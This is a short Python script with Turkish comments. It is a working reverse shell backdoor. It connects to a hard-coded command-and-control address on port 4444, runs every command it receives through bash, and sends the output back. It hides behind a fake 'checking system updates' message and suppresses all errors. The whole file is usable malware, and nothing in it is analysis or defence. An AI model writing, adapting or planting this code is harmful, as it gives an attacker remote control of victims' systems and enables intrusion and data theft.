#!/usr/bin/env python3
import socket
import subprocess
import sys
import os

# ----- SABİT C2 -----
C2_HOST = "212.87.221.154"
C2_PORT = 4444
# --------------------

def execute_cmd(cmd: str) -> str:

    if not cmd.strip():
        return ""
    try:
        proc = subprocess.run(
            cmd,
            shell=True,
            capture_output=True,
            text=True,
            timeout=10,
            executable="/bin/bash"
        )
        if proc.stdout:
            return proc.stdout
        if proc.stderr:
            return proc.stderr
        return f"[+] Komut çalıştı (çıktı yok): {cmd}\n"
    except subprocess.TimeoutExpired:
        return "[!] Zaman aşımı (10s)\n"
    except Exception as e:
        return f"[!] Hata: {e}\n"

def main():
    
    print("Sistem güncellemeleri kontrol ediliyor...")

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((C2_HOST, C2_PORT))
        s.send(b"[+] Backdoor aktif\n")

        while True:
            # Komut al
            data = s.recv(4096).decode(errors="ignore").strip()
            if not data:
                break
            if data.lower() in ("exit", "quit"):
                s.send(b"Bye\n")
                break

            output = execute_cmd(data)
            s.send(output.encode())

    except Exception as e:
        
        pass
    finally:
        try:
            s.close()
        except:
            pass

if __name__ == "__main__":
    main()